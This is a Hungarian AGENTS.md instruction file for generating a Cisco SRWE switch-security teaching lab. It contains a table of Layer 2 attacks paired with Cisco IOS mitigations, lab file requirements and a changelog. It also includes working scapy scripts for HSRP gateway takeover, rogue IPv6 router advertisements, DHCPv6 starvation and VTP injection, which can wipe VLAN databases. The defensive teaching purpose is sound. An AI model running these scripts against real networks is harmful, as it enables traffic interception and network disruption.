# AGENTS.md — AI-instrukció: SRWE M10–11 Laborfeladat Automatizált Előállítása

*Dokumentum-verzió: v3.11 | Utolsó frissítés: 2026-12-19*

## RÉSZ 0 — KIEGÉSZÍTŐ TÁMADÁSI JAVASLATOK (bővítési roadmap)

> **Platform-megjegyzés:** az alábbi scapy-vázak mintakódok; átvételkor használják az `attacker/_common.py` `pick_iface`/`mac_of`/`ip_of`/`ensure_privileges` segédfüggvényeit, és a docstringben Windows PowerShell-példát is adjanak (`& .\.venv\Scripts\python.exe ... "Ethernet" ...`).
>
> Ez a szekció a jelenlegi **12 fázist** egészíti ki olyan Layer 2 (és L2+/L3-határ) támadásokkal, amelyek **nincsenek** a mai laborban, de valódi Cisco IOS környezetben reprodukálhatók (scapy- vagy CLI-alapon), és mindegyikhez létezik konkrét Cisco mitigation. A cél, hogy a csomag a következő iterációkban (13–16. fázis) fokozatosan, prioritási sorrendben bővüljön. Minden javasolt támadáshoz tartozik egy `mitigations.yml`-szekciónév, nehézségi fok (1–5) és prioritás (1 = legfontosabb, mert leginkább hiányzik és legmagasabb oktatási/biztonsági értékű). A prioritás a labor-relevancia + hiány + Cisco IOS támogatottság hármasából áll össze.

### 0.1 Új támadások értékelő táblázata

| #  | Támadás neve | Réteg | Eszközök | Cisco IOS mitigation (konkrét parancsok) | mitigations.yml szekció | Nehézség (1–5) | Prioritás (1–12) |
| -- | ---- | ---- | ---- | ---- | ---- | ---- | ---- |
| 1  | HSRP/VRRP/GLBP eltérítés (FHRP takeover) | L2+/L3 | scapy (HSRP hello, prio 255) | `standby 1 authentication md5 key-string <kulcs>`; `standby 1 priority 110`; `standby 1 preempt` | `fhrp-authentication` | 3 | 1 |
| 2  | IPv6 Router Advertisement spoofing (rogue RA → IPv6 MITM) | L2+ | scapy (`ICMPv6ND_RA`) | `ipv6 nd raguard policy HOST` + `device-role host`; `ipv6 nd raguard attach-policy HOST` az access portokon | `ipv6-ra-guard` | 2 | 2 |
| 3  | DHCPv6 starvation/spoofing (IPv6 változat) | L2+ | scapy (`DHCP6_Solicit`/`DHCP6_Advertise`) | `ipv6 dhcp guard policy SRV` + `device-role server`; `ipv6 dhcp guard attach-policy` a trust portokon, kliensportokon tiltás | `dhcpv6-guard` | 3 | 3 |
| 4  | VTP injection (VLAN-tábla felülírás) | L2 | scapy (VTP summary/subset, magasabb rev. szám) | `vtp mode transparent` VAGY `vtp password <jelszó>`; `vtp version 3` + `vtp primary` | `vtp-hardening` | 3 | 4 |
| 5  | IPv6 NDP poisoning (ARP-ekvivalens, NA spoof) | L2+ | scapy (`ICMPv6ND_NA` override) | `ipv6 nd inspection policy`; `ipv6 nd inspection attach-policy`; `device-tracking policy` + binding | `ipv6-nd-inspection` | 3 | 5 |
| 6  | Rogue STP BPDU injection port-lopásra (port-theft, nem root-takeover) | L2 | scapy (`STP` inferior/kevert BPDU) | `spanning-tree portfast`; `spanning-tree bpduguard enable` (access); `spanning-tree guard root` (uplink) | `stp-bpduguard` | 3 | 6 |
| 7  | EtherChannel/LACP negotiation attack (jogosulatlan trunk) | L2 | scapy (LACP LACPDU injektálás) | `channel-group x mode on` (no negotiation) VAGY access portokon `channel-protocol` tiltás; `switchport nonegotiate` | `etherchannel-guard` | 4 | 7 |
| 8  | Private VLAN escape (secondary→primary átugrás) | L2 | scapy/CLI (proxy-cím + router-MAC célzás) | PACL a primary SVI-n: `ip access-list` + `access-map`; `switchport protected`; L3-szűrés a gateway-en | `pvlan-protection` | 4 | 8 |
| 9  | 802.1X bypass / EAP relay (NAC megkerülés) | L2 | hostapd/EAP relay, scapy (EAPOL) | `dot1x system-auth-control`; `authentication host-mode single-host`; `dot1x pae authenticator`; MACsec (`macsec`) | `dot1x-hardening` | 5 | 9 |
| 10 | SNMP community string exploitation (L2 pozícióból) | L2+ | `snmpwalk`/scapy (SNMP get/set) | `no snmp-server community public`; `snmp-server group ... v3 priv`; `snmp-server user ... v3 auth sha priv aes`; ACL a community-n | `snmp-hardening` | 2 | 10 |
| 11 | Broadcast/multicast storm (storm-control bypass) | L2 | scapy (broadcast flood) | `storm-control broadcast level 1.00`; `storm-control multicast level 1.00`; `storm-control action shutdown` | `storm-control` | 2 | 11 |
| 12 | CDP table exhaustion (CDP tábla-túlcsordulás) | L2 | scapy (sok hamis `CDPv2` szomszéd) | `no cdp run` (globális) VAGY `no cdp enable` (access port); CPU-védelem CoPP-pel | `cdp-hardening` | 2 | 12 |

> **Megvalósíthatósági megjegyzés:** a scapy natívan támogatja az STP, LACP, CDP, HSRP, VTP, EAPOL és a teljes ICMPv6/DHCPv6 réteget (`scapy.contrib` modulok: `ospf`, `lacp`, `vtp`, `cdp`; az IPv6/HSRP a core-ban). A `scapy.contrib.lacp` és `scapy.contrib.cdp` importot igényelhet (`from scapy.contrib.lacp import *`). A 802.1X/EAP relay a legösszetettebb (élő RADIUS-backend és egy második NIC kell hozzá), ezért kapta az 5-ös nehézséget.

### 0.2 Ajánlott felvételi sorrend (következő 13–16. fázis)

A prioritási táblázat alapján a **legközelebbi bővítés 4 fázissal** ajánlott, mert ezek fedik le a legnagyobb hiányt a legkisebb infrastruktúra-többlettel, és közvetlenül illeszkednek az SRWE M10–11 tananyag FHRP- és IPv6-biztonsági témáihoz:

| Új fázis | Támadás | Indoklás |
| -- | ---- | ---- |
| **13.** | HSRP/VRRP/GLBP eltérítés | Klasszikus gateway-MITM, közvetlenül bővíti a 12. fázis (ICMP redirect) gateway-témáját; csak R1-konfig kell. |
| **14.** | IPv6 RA spoofing (rogue RA) | A labor jelenleg tisztán IPv4; az IPv6 MITM a legnagyobb lefedettségi hiány, és az RA Guard egyszerűen demózható. |
| **15.** | DHCPv6 starvation/spoofing | Logikusan a 14. fázis után (IPv6 kontextus már felépítve); a DHCPv6 Guard a DHCP snooping IPv6-megfelelője. |
| **16.** | VTP injection | Tiszta L2, látványos (teljes VLAN-adatbázis törölhető egyetlen kerettel); `vtp mode transparent` triviális, de tanulságos védelem. |

**Sorrendfüggőség:** a 15. fázis (DHCPv6) kötelezően a 14. (IPv6 RA) UTÁN jöjjön, mert az IPv6-cím/kontextus felépítése az RA-fázisban történik. A 13. és 16. fázis egymástól független, bárhova beilleszthető.

### 0.3 Javasolt új fázisok — leírás + scapy vázak

#### 13. fázis — HSRP eltérítés (FHRP takeover)
A támadó 255-ös prioritású HSRP Hello-kat küld a virtuális IP-re, átveszi az Active szerepet, így az alapértelmezett gateway forgalma rajta megy keresztül (MITM). Védelem: MD5/kulcs-authentikáció a `standby` csoporton.

```python
#!/usr/bin/env python3
"""HSRP takeover: maximális (255) prioritású Hello-val átveszi az Active gateway-t.
Futtatás: sudo python hsrp_hijack.py <IFACE> 172.16.10.1 172.16.10.66
    <IFACE> = eth0 (Linux) / en0 (macOS) / Ethernet (Windows; Npcap + emelt PowerShell)
    argv1=iface, argv2=virtuális IP (VIP), argv3=támadó valós IP
"""
import sys
from scapy.all import Ether, IP, UDP, sendp, conf
from scapy.contrib.hsrp import HSRP

def main():
    iface, vip, atk_ip = sys.argv[1], sys.argv[2], sys.argv[3]
    conf.iface = iface
    # HSRP v1: UDP/1985, multicast 224.0.0.2, prio=255, Coup/Hello state
    pkt = (Ether(dst="01:00:5e:00:00:02") /
           IP(src=atk_ip, dst="224.0.0.2", ttl=1) /
           UDP(sport=1985, dport=1985) /
           HSRP(group=1, priority=255, virtualIP=vip, state=16,  # 16=Active
                auth="cisco"))
    print(f"[*] HSRP takeover indul (VIP={vip}, prio=255)...")
    sendp(pkt, loop=1, inter=1, iface=iface, verbose=0)  # Ctrl+C-ig

if __name__ == "__main__":
    main()
```

#### 14. fázis — IPv6 RA spoofing (rogue Router Advertisement)
A támadó hamis RA-kat szór, saját magát hirdeti IPv6 default routerként (és/vagy DNS-ként), így a kliensek rajta keresztül építik fel az IPv6 alapértelmezett útvonalat → IPv6 MITM. Védelem: `ipv6 nd raguard` az access portokon (csak a valódi router portja lehet `device-role router`).

```python
#!/usr/bin/env python3
"""Rogue IPv6 Router Advertisement: a támadót hirdeti default IPv6 gateway-ként.
Futtatás: sudo python ipv6_ra_spoof.py <IFACE>
"""
import sys
from scapy.all import Ether, IPv6, sendp, conf
from scapy.all import (ICMPv6ND_RA, ICMPv6NDOptSrcLLAddr,
                       ICMPv6NDOptPrefixInfo)

def main():
    from _common import pick_iface
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    atk_mac = conf.iface.mac if hasattr(conf.iface, "mac") else "02:11:22:33:44:55"
    ra = (Ether(src=atk_mac, dst="33:33:00:00:00:01") /
          IPv6(src="fe80::bad:c0de", dst="ff02::1") /
          ICMPv6ND_RA(routerlifetime=1800, prf=1) /          # prf=1: high preference
          ICMPv6NDOptSrcLLAddr(lladdr=atk_mac) /
          ICMPv6NDOptPrefixInfo(prefix="2001:db8:bad::", prefixlen=64,
                                validlifetime=1800, preferredlifetime=1800))
    print("[*] Rogue RA szórás indul (prf=high)...")
    sendp(ra, loop=1, inter=3, iface=iface, verbose=0)  # Ctrl+C-ig

if __name__ == "__main__":
    main()
```

#### 15. fázis — DHCPv6 starvation/spoofing
Két változat: (a) *starvation* — tömeges `Solicit` különböző DUID-okkal kimeríti a DHCPv6 poolt; (b) *spoofing* — hamis `Advertise`/`Reply` küldése (rogue DHCPv6 szerver), amivel a támadó DNS-t/paramétereket osztogat. Védelem: `ipv6 dhcp guard` — csak a trust portokon engedélyezett szerver-válasz.

```python
#!/usr/bin/env python3
"""DHCPv6 starvation: sok véletlen DUID-dal Solicit-ot küld, kimeríti a poolt.
Futtatás: sudo python dhcpv6_starve.py <IFACE> 5000
"""
import sys, random
from scapy.all import Ether, IPv6, UDP, sendp, conf
from scapy.all import (DHCP6_Solicit, DHCP6OptClientId, DUID_LLT,
                       DHCP6OptIA_NA)

def rand_duid():
    mac = "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.getrandbits(8) for _ in range(5))
    return DUID_LLT(lladdr=mac)

def main():
    from _common import pick_iface
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    count = int(sys.argv[2]) if len(sys.argv) > 2 else 5000
    conf.iface = iface
    print(f"[*] DHCPv6 starvation: {count} Solicit a(z) {iface}-n...")
    for i in range(count):
        pkt = (Ether(dst="33:33:00:01:00:02") /
               IPv6(dst="ff02::1:2") /              # All_DHCP_Relay_Agents_and_Servers
               UDP(sport=546, dport=547) /
               DHCP6_Solicit(trid=random.randint(0, 0xffffff)) /
               DHCP6OptClientId(duid=rand_duid()) /
               DHCP6OptIA_NA(iaid=random.randint(0, 0xffffffff)))
        sendp(pkt, verbose=0)
        if i % 500 == 0:
            print(f"[+] elküldve: {i}")
    print("[!] Kész. Nézd a DHCPv6 pool kihasználtságát R1-en.")

if __name__ == "__main__":
    main()
```

#### 16. fázis — VTP injection (VLAN-adatbázis felülírás)
A támadó egy a jelenleginél **magasabb revíziószámú** VTP subset-advertisementet injektál a trunkre; a VTP domainben lévő switchek elfogadják és felülírják a VLAN-adatbázisukat (akár az összes VLAN törlése). Védelem: `vtp mode transparent` (nem vesz részt a szinkronban) vagy `vtp password`, illetve VTPv3 + `vtp primary`.

```python
#!/usr/bin/env python3
"""VTP injection váz: magas revíziószámú VTP subset advertisement a trunkön.
MEGJEGYZÉS: trunk-portra kötött attacker és egyező VTP-domain kell hozzá.
Futtatás: sudo python vtp_inject.py <IFACE> LABDOMAIN 999
"""
import sys
from scapy.all import Ether, Dot3, LLC, SNAP, sendp, conf
from scapy.contrib.vtp import VTP, VTPSummaryAdvertisement  # scapy.contrib

def main():
    from _common import pick_iface
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    domain = sys.argv[2] if len(sys.argv) > 2 else "LABDOMAIN"
    rev = int(sys.argv[3]) if len(sys.argv) > 3 else 999
    conf.iface = iface
    # VTP a 802.3/SNAP keretben megy (OUI 00000c, code 2003), dst 01:00:0c:cc:cc:cc
    pkt = (Dot3(dst="01:00:0c:cc:cc:cc", src=conf.iface.mac) /
           LLC(dsap=0xaa, ssap=0xaa, ctrl=3) /
           SNAP(OUI=0x00000c, code=0x2003) /
           VTP(domain=domain, rev=rev))   # magas rev → a switchek átveszik
    print(f"[*] VTP injection (domain={domain}, rev={rev})...")
    sendp(pkt, iface=iface, verbose=0)
    print("[!] Kész. Ellenőrzés: 'show vtp status' + 'show vlan brief' a switcheken.")

if __name__ == "__main__":
    main()
```

> **Figyelem (laborbiztonság):** a 13–16. fázis újratámadás-része is a „támadás → megfigyelés → védelem → újratámadás (elhiúsul)" mintát kövesse. A VTP injection különösen destruktív (teljes VLAN-adatbázist törölhet) — csak izolált laborban, konfigmentés után futtatható.

---

## Reprodukciós szempontok

> Cél: egy AI-asszisztens (vagy fejlesztő) a semmiből reprodukálja a teljes labort az alábbi instrukció alapján.

---

## RÉSZ 1 — REPRODUKCIÓS INSTRUKCIÓ (generáláshoz)

### 1.1 Kontextus megadása az AI-nak

```
Feladat: Készíts egy teljes hallgatói laboranyag-csomagot a Cisco NetAcad
"Switching, Routing and Wireless Essentials" (SRWE) v7.0 Modul 10 (LAN
Security Concepts) és Modul 11 (Switch Security Configuration) tananyaghoz.

Követelmények:
- FIZIKAI eszközök (2× Cisco switch, 1× router, 4× PC/gép: PC-A admin, PC-V, PC-W, ATTACKER — Linux / macOS / Windows)
- A TÁMADÓ kliens PYTHON kódot futtat (scapy), nem kész eszközöket
- A CISCO konfiguráció YAML-fájlban van definiálva, és Python (netmiko)
  tölti fel az eszközökre
- 12 különböző L2-támadás, mindegyikhez a hozzá tartozó védelem
- Fázisonkénti menet: támadás → megfigyelés → védelem felkonfigurálása →
  újratámadás (el kell hiúsulnia)
- Magyar nyelvű, jól formázott Markdown dokumentáció
```

### 1.2 Kötelező fázislista (12 támadás, fix sorrend)

| Fázis | Támadás                                | Védelem (YAML-szekció)         |
| ----- | -------------------------------------- | ------------------------------ |
| 1     | MAC address table overflow (CAM flood) | `port-security`                |
| 2     | MAC spoofing                           | `port-security` (sticky)       |
| 3     | DHCP starvation                        | `dhcp-snooping` (+ rate limit) |
| 4     | DHCP spoofing (rogue DHCP)             | `dhcp-snooping` (trust)        |
| 5     | ARP poisoning (kétirányú MITM)         | `dai`                          |
| 6     | STP manipulation (root takeover)       | `stp-guard`                    |
| 7     | VLAN hopping (DTP)                     | `vlan-hop`                     |
| 8     | CDP recon + nyílt Telnet               | `hardening`                    |
| 9     | 802.1Q double-tagging                  | `native-vlan-hardening`        |
| 10    | IP spoofing                            | `ip-source-guard`              |
| 11    | LLDP recon (+ hamis LLDPDU injektálás) | `lldp-hardening`               |
| 12    | ICMP redirect (gateway MITM)           | `icmp-redirect`                |

**Sorrendfüggőség:** a 10. fázis (IPSG) kötelezően a 3–4. (DHCP snooping) UTÁN kell hogy fusson, mert a binding-tábla nélkül az IPSG minden userforgalmat eldob.

### 1.3 Kötelező fájllista

```
srwe-lab/
├── inventory.yml           (S1, S2, R1 — hálózati paraméterek)
├── configs/baseline.yml    (VÉDTelen, de elérhető állapot; ssh+TELNET, cdp be, ip redirects be)
├── configs/reset.yml       (explicit reset — fázisonkénti előkészítéshez)
├── configs/mitigations.yml (10 szekció, post-show-parancsokkal)
├── push_config.py          (netmiko YAML→Cisco pusher; --prepare N + interaktív MAC-kérdés)
├── verify.py               (30 regex-ellenőrzés, Pipa/Hiba, JSON-kimenet — nem ad jegyet és nem pontoz)
├── attacker/*.py           (12 scapy szkript + _common.py, mindegyik root/Admin joggal fut)
├── docs/srwe-labor-konyv.md        (összevont, lépésről lépésre könyv)
├── docs/hallgatoi-feladatlap.md    (hallgatói munkalap, 12 fázis kitöltendő)
├── docs/reflexios-lap.md           (protokoll/adatvédelmi reflexió, rubrikával)
└── docs/index-es-deploy-checklist.md (oktatói telepítési és deployment checklist)
```

### 1.4 Technikai kötöttségek

- **Attacker szkriptek:** scapy, platformfüggetlen jogosultság- és interfészkezelés (`attacker/_common.py`: `pick_iface`, `mac_of`, `ip_of`, `ensure_privileges`), véletlenszerű MAC-generálás, `[...] hogyan kell meghívni` docstringgel mindhárom OS-re
- **Pusher:** netmiko `ConnectHandler`, `send_config_set`, `save_config`; az `interface`/`interface range` kulcsok felismerése; **nem szúr be automatikus `exit`-et** — a YAML-szekcióknak explicit `exit`-et kell tartalmazniuk
- **Fázisonkénti reset:** `python push_config.py inventory.yml --prepare N` = `reset.yml` → `baseline.yml` → az `1..N-1` fázisok védelmei. A `reset.yml` minden mitigationt kikapcsol és megtisztítja a dinamikus táblákat; így pl. a 7. fázis nem kapcsolja ki előre a 8. fázis CDP-felderítését.
- **Interaktív MAC:** a PC-W statikus IP-je miatt az `ip-source-guard` szekció `{pc_w_mac}` placeholdert használ. A `push_config.py` ezt **kötelezően a hallgatótól kérdezi be** (normalizálja IOS `aabb.ccdd.eeff` alakra), legfeljebb 3 próbálkozással. Nincs külön MAC-fájl, nincs extra CLI-kapcsoló és nincs inventory-mező; nem-TTY esetén egyértelmű hiba.
- **Verify:** show-parancs kimenet ellenőrzése reguláris kifejezésekkel; pozitív (KELL) és negatív (NEM SZABAD) minták; `--verbose`, `--json`, `--only` opciók; Pipa/Hiba kimenet + exit kód (0, ha minden átment) — **nem ad jegyet és nem pontoz**. A 30 ellenőrzés között R1 `Gi0/1.99` redirect, S1/S2 IPSG és a PC-W statikus source-binding is szerepel.
- **Baseline követelmény:** sebezhető (nincs egy védelem sem), DE elérhető (SSH+Telnet menedzsmenten, CDP fut, `ip redirects` bekapcsolva)
- **Reflexiós lap követelménye:** MITM-elemzés HTTP/HTTPS(SNI, stripping, rogue CA)/DNS(DNSSEC vs DoH/DoT)/SNMP/NTP és más protokollok felett; GDPR-elvpárosítás; dilemmakérdések (TLS-interceptió, DoH-központosítás)

---

*Dokumentum-verzió: v3.11 | Utolsó frissítés: 2026-12-19*

---

## VÁLTOZÁSNAPLÓ

> Munkamenetre vonatkozó változásnapló. Minden módosítás timestamp-pel (ÉÉÉÉ-HH-NN).

> - **2026-12-19 (v3.11):** **Harmadik teljes repó-audit — 9 hiba javítva.** (1-4) `verify.py`: a port-security fejléce `Secure Port` (két szó), a DAI trust state a `show ip arp inspection interfaces` kimenetéből, a DAI statisztika `Vlan Forwarded Dropped` fejléccel, az LLDP pedig `Tx/Rx State:` sorokból ellenőrzendő; mindegyikhez valós IOS-minta került a `tests/test_verify.py`-be. (5) `cdp_telnet_recon.py`: `scapy.contrib.cdp` import és TLV-dekódolás (eszköz, platform, IOS-verzió, port) — a docstring által ígért adatok most tényleg megjelennek. (6) `lldp_recon.py`: `scapy.contrib.lldp` import és TLV-dekódolás (rendszernév, port, képességek, menedzsment-IP). (7) A 7. fázis szövege nem állítja többé, hogy a statikus access port trunkká egyeztethető — a DTP jelenlése csak az egyeztetés engedélyezettségét jelzi. (8) Az 5. és 12. fázis PC-V-címére `<PC-V-IP>` placeholder került DHCP-s magyarázattal (a pool nem garantál `.20`-t). (9) LLDP TLV-docstring: 9 bites hosszmező. Tesztek 86-ra bővülve, a könyv beágyazott másolatai újraszinkronizálva. Instrukció v3.11-re frissítve.

> - **2026-12-18 (v3.10):** **Második teljes repó-audit — 12 hiba javítva.** (1-2) `stp_takeover.py`: a rogue BPDU most 802.3/LLC keret (`Dot3/LLC/Raw`, hosszmező `0x0026`, nem EtherType `0x9000`), Message Age pedig 0 (nem 20) — a Cisco STP így nem utasítja el. (3) A megbízhatatlan `brctl`-alapú „alternatíva” törölve a szkriptből és a dokumentumokból (port nélküli bridge nem küld BPDU-t). (4-6) `vlan_double_tag.py`: a külső címke alapértelmezése 10, és a baseline/reset az S1↔S2 Fa0/24 trunkon natív VLAN 10-et állít be — a double-tagginghez a belépési access VLAN és a trunk natív VLAN-ja most megegyezik; a 9. fázis védelme továbbra is 999-re vált. (7-10) `verify.py`: a DHCP trust/rate-limit ellenőrzések most kifejezetten megkövetelik, hogy a támadó Fa0/3 untrusted és rate-limited legyen; az IPSG mindkét S1-portot megköveteli; a `show ip verify source` regexei a rövid `Fa0/x` alakot is elfogadják. (11-12) Dokumentáció: 10 védelmi szekció, aktuális v3.10 verzió, README TTY/MAC-prompt megjegyzés. Tesztek bővítve, a könyv beágyazott másolatai újraszinkronizálva. Instrukció v3.10-ra frissítve.

> - **2026-12-18 (v3.9):** **Teljes repó-audit — 7 hiba javítva.** (1) `icmp_redirect.py`: a redirect alapértelmezett célja `8.8.8.8/32` (korábban `0.0.0.0/0`, ami nem egyezett a dokumentált `ip route get 8.8.8.8` megfigyeléssel). (2) `dhcp_starve.py`: véletlen 6 bájtos `chaddr` minden DISCOVER-hez (a BOOTP első 6 bájtja a kliens-azonosító; a L2 forrás-MAC változatlan marad a port-security miatt). (3) `cdp_telnet_recon.py`: a nyitott Telnet-portot a banner késése ellenére is nyitottként jelzi. (4) `lldp_recon.py`: a `--inject` flag nem kerül interfész-névként feldolgozásra. (5) `configs/reset.yml`: a 8. fázis `service password-encryption`, console `login`/`password` és `ip ssh version 2` állapotát is visszaállítja — a reset+baseline determinisztikus. (6-7) Deploy-checklist és hallgatói lap pontosítása. Tesztek 82-re bővülve, a könyv beágyazott másolatai újraszinkronizálva. Instrukció v3.9-ra frissítve.

> - **2026-12-18 (v3.8):** **Labor-stabilitás és hitelesség.** (1) Fázisonkénti előkészítés: `configs/reset.yml` + `push_config.py --prepare N` (reset → baseline → 1..N-1 védelem), így a fázisok nem rontják egymást — a CDP-t most a 8. fázis `hardening` szekciója kapcsolja ki, nem a 7. fázis. (2) A PC-W statikus IP-jéhez az `ip-source-guard` statikus source-bindingot kap; a MAC-címet a `push_config.py` **interaktívan, kötelezően bekéri** (nincs külön fájl/CLI-argumentum/inventory-mező), és IOS formátumra normalizálja. (3) R1 baseline önellátó SSH/Telnet-elérhetőséget kap. (4) `verify.py`: 30 ellenőrzés (új: R1 `Gi0/1.99` redirect, S2 IPSG, S2 statikus binding), valós IOS-kimenetekre igazított regexek és `alt_cmd` fallback. (5) Attacker javítások: LLDP TLV-keretezés, 35 bájt STP BPDU, ARP-feloldási hibakezelés, `0.0.0.0` ellenőrzés, Windows-barát `sniff_for`. (6) Packet Tracer kompatibilitási tartalom törölve (GNS3/EVE-NG/CML említések megmaradtak). Tesztek bővítve; a könyv beágyazott másolatai szinkronban vannak. Instrukció v3.8-ra frissítve.

> - **2026-12-17 (v3.7):** **Az instrukciós dokumentum `AGENTS.md`-re került a repo gyökerébe.** A korábbi `docs/AI-instrukcio.md` átkerült a gyökérbe és átneveződött szabványos AI-ügynök-instrukciós névre (`git mv`, így a története megmaradt). Frissítve minden hivatkozás: `README.md` (repó-struktúra táblázat + bővítési roadmap) és `docs/srwe-labor-konyv.md` (28. fejezet). A régi v2.6-os bejegyzésben szereplő `AI-instrukcio.md` név történelmi tény maradt; a jelenlegi elérési út mindenütt `AGENTS.md`. Instrukció v3.7-re frissítve.

> - **2026-12-15 (v3.6):** **Teljes körű UTF-8 + Windows/Linux/macOS támogatás.** Új `attacker/_common.py`: platformfüggetlen interfészválasztás (`pick_iface`: argv > első nem-loopback > scapy alapértelmezett), `mac_of`/`ip_of` (`get_if_hwaddr`/`get_if_addr` a `conf.iface.mac`/`.ip` helyett), `sniff_forever` (1 mp-es ciklus a megbízható Ctrl+C-hez Windowson), `ensure_utf8_stdout`, `ensure_privileges`. Mind a 12 szkript ezt használja; a `sudo python ... eth0` rövidítés mellé Windows PowerShell-példa és `en0`/`Ethernet` megfelelő került a docstringekbe. A `push_config.py` kivételkezelése `NetmikoBaseException` + `SSHException` + `OSError`re bővült. Új `.editorconfig`, `.gitattributes`, `tests/test_encoding.py`, `tests/test_book_script_sync.py`, `tests/test_attacker_common.py`; a CI mátrisa `ubuntu-latest`/`windows-latest`/`macos-latest` × Python 3.10/3.12. A könyv 12 beágyazott szkriptmásolata újraszinkronizálva a repóval. Dokumentált kivétel: a 12. fázis ICMP-redirectje Linux áldozat VM-et igényel (macOS/Windows `_sysctl_`-nincs). A korábbi „Latin-1re állítottam VSCode-ban" kerülőút **nem** elfogadott végállapot: a repo egységesen UTF-8.
> - **2026-12-15 (v3.5):** **1. fázis: a CAM flood unicast cél‑MAC‑re állt át.** A `mac_flood.py` korábban broadcast célra (`ff:ff:ff:ff:ff:ff`) küldte a véletlen forrás‑MAC‑ú kereteket — a switch azonban a broadcastöt üres CAM mellett is minden portra kiküldi, így a „PC‑V idegen forgalmat lát” megfigyelés semmit nem bizonyított. A szkript most a gateway (R1, `172.16.10.1`) unicast MAC‑ét használja célként: alapértelmezésben scapy `getmacbyip()`-vel oldja fel (a telepített scapy 2.8.0-ban ez nem fogad `iface=` paramétert, ezért `conf.iface` elegendő), opcionális 3. argumentumként felülírható; ha a feloldás sikertelen, hibát ír és kilép. A kétargumentumos futtatási parancs változatlan. A megfigyelés bizonyítéka: a CAM feltöltése után a gateway által a véletlen forrás‑MAC‑ekre visszaküldött ICMP port‑unreachable válaszok cél‑MAC‑e már nincs a táblában, így a switch azokat *unknown unicast*‑ként a PC‑V Fa0/1‑ére is kiküldi (a támadás elején még csak a Fa0/3‑ra mennek). Frissítve: `attacker/mac_flood.py`, a konyv §19.1 beágyazott másolata és az 1. fázis megfigyelési szövege (`ether host <GW‑MAC>` szűrő, `not arp` tipp törölve), a hallgatói feladatlap (PC‑V megfigyelés + „Miért nem broadcast?” kérdés), a reflexiós lap 1. sora, valamint új regressziós teszt a `tests/test_attacker_scripts.py`-ben. A CAM VLAN‑hoz kötött, de a támadó (Fa0/3), PC‑V (Fa0/1) és R1 (Gi0/1.10) mind VLAN 10‑ben van; a sima 2960 ~8024 szabad CAM‑bejegyzését a 10 000 keret biztosan feltölti. Instrukció v3.5-re frissítve.

> - **2026-11-24 (v3.4):** **vty vonalak: `login` → `login local` (S1, S2 baseline).** Ok: `login` (line-jelszó) mellett az SSH a line-password-öt ellenőrzi, nem a `username`-adatbázist — így a netmiko `admin`/`cisco123` belépése nem érvényesülne. `login local`-al a vty-n a `username admin privilege 15 secret cisco123` adatbázis szolgálja ki az SSH-t ÉS a telnetet is. A `password ciscotelnet` sor a vty-ban megmarad, de `login local` mellett inaktív (funkciója: a 8. fázis `service password-encryption` demójában a `show run` mutatja az encryptált line-password-öt). Frissítve: `configs/baseline.yml` (S1+S2 vty szekció), konyv beágyazott baseline-másolatok, deploy-checklist VTY-elvárás blokk. A konyv 20.1 kézi konzol-blokkjai már `login local`-t tartalmaztak; a mitigations `hardening` szekció szintén `login local`-t használ — konzisztens a teljes lánc. A 8. fázis telnet-demója változatlanul játszható: a telnet most username-t is kér (a gyengeség maga a plaintext protokoll, nem a jelszó-mechanizmus).

> - **2026-11-24 (v3.3):** **`enable secret cisco123` hozzáadva a baseline-hoz (S1, S2).** Ok: a vty line-okon `password ciscotelnet` + `login` van, így telnetes belépéskor a laborzó user EXEC (`>`) szintjén ragad, és az `enable` parancs nincs hova vigye — a további fázisok pushja elakad. Fix: `enable secret cisco123` bekerült S1 és S2 global szekciójába (a `username` sor elé), a konyv 20.1 kézi konzol-blokkjaiba, a beágyazott baseline-másolatokba és a deploy-checklist 1.2 VTY-ELVÁRÁS blokjába. Így telnet ÉS ssh egyaránt használható a labor bármely pontján, bármely fázis push-olható. Az R1 szekciója változatlan (a korábbi `Gi0/0` interfész volt törölve; az R1 aktív router). Megjegyzés: a secret az inventory.yml `secret: cisco123` mezejével egyezik — a netmiko `enable()` is működik.

- **2026-11-24 (v3.2):** **9. fázis dokumentációs kiegészítés.** A `docs/srwe-labor-konyv.md` 9. fázis szakaszába szerkesztői megjegyzés került: a NATIVE_BLACKHOLE (VLAN 999) védelem mellett leírásra került a `vlan dot1q tag native` alternatíva, a két technika előnyeinek/hátrányainak és platform-támogatottságának (valós IOS vs. emulátorok) összehasonlításával. A konfiguráció nem változott: a native-vlan-hardening szekció továbbra is a 999-es BLACKHOLE-módszert pusholja, a menedzsment VLAN 99 marad (10.0.99.0/8). Az `0ebbf91` (10.0.0.0/8 mgmt) módosítás revertálva (ee972ad), a végső címzés a v3.1-es terv szerint érvényes. Instrukció v3.2-re frissítve.

- **2026-11-19 (v3.1):** **Címzési terv átdolgozva — vegyes címzés.** A VLAN 99 (menedzsment) /8-as címzése marad a könnyű konfigurációért (`10.0.99.0/8`, PC-A címe változatlan); a VLAN 10 és VLAN 20 user alhálózatai a `172.16.0.0/12` tartomány /24-es alhálózataira térnek át. Új címzés: VLAN 10 = `172.16.10.0/24` (GW `172.16.10.1`, PC-V DHCP `.11`–`.254`, ATTACKER statikus `.66`), VLAN 20 = `172.16.20.0/24` (GW `172.16.20.1`, PC-W `.10`). Frissítve: `configs/baseline.yml` (Gi0/1.10/.20 IP + DHCP-pool), `inventory.yml` (`user_subnet`, `legit_gateway`, `legit_dhcp`), mind a 7 érintett `attacker/` szkript alapértéke és példaparancsa (arp_spoof, icmp_redirect, ip_spoof, mac_flood, mac_spoof, rogue_dhcp, vlan_double_tag), a könyv §12 Mermaid-ábrája + IP-táblázatai + DHCP-megjegyzése + beágyazott szkript-másolatai, a hallgatói feladatlap támadási parancsai és a deploy-checklist. A SSH-fix és a verify.py (IP-semleges regexek) nem változott. Instrukció v3.1-re frissítve.

